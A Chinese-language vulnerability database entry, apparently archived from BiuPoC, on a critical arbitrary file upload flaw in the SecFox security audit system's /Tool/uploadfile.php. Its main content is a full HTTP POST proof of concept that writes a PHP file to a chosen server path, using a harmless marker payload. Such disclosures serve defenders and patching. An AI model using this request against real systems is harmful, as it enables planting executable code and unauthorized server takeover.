---
title: 网神SecFox 安全审计系统 /Tool/uploadfile.php 路径存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: SecFox
published: '2023-03-14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1b0399a4-698b-4d6d-8036-a87b7347b9bd
biupoc_url: https://poc.biu.life/ti/WoBqNgBLfCFVMnNz1UNoDL58VlhOrp2Qz6eKIIYHlnSgHyLctfPHBjahzsTAdQKz8-5jwvu4XVvX5nXVlH-RGfl5bPc8zwEAlNYX9JgDTdCkXjYkwV1p257NgNOSLn-MtarbRff4FqU2LZrD-POs_vLg7LY
references:
- https://stack.chaitin.com/vuldb/detail/1b0399a4-698b-4d6d-8036-a87b7347b9bd
---

# 网神SecFox 安全审计系统 /Tool/uploadfile.php 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WoBqNgBLfCFVMnNz1UNoDL58VlhOrp2Qz6eKIIYHlnSgHyLctfPHBjahzsTAdQKz8-5jwvu4XVvX5nXVlH-RGfl5bPc8zwEAlNYX9JgDTdCkXjYkwV1p257NgNOSLn-MtarbRff4FqU2LZrD-POs_vLg7LY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：SecFox
- **收录日期**：2023-03-14
- **PoC 状态**：Public

## 描述

网神SecFox 安全审计系统 /Tool/uploadfile.php 路径存在任意文件上传漏洞

## PoC

```http
POST /Tool/uploadfile.php HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Content-Length: 304
Content-Type: multipart/form-data; boundary=2fa4b9c0946cfce9dbfa082244377447
Cookie: PHPSESSID=fd847fe4280e50c2c3855ffdee69b8f8
Origin: http://[REDACTED]
Referer: http://[REDACTED]/Tool/uploadfile.php
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0

--2fa4b9c0946cfce9dbfa082244377447
Content-Disposition: form-data; name="file_upload"; filename="contents.php"
Content-Type: application/octet-stream

testxep
--2fa4b9c0946cfce9dbfa082244377447
Content-Disposition: form-data; name="txt_path"

/home/xep.php
--2fa4b9c0946cfce9dbfa082244377447--
```

独立文件：[`pocs/2023/2023_网神secfox-安全审计系统-tool-uploadfile-php-路径存在任意文件上传漏洞.http`](../../pocs/2023/2023_网神secfox-安全审计系统-tool-uploadfile-php-路径存在任意文件上传漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/1b0399a4-698b-4d6d-8036-a87b7347b9bd
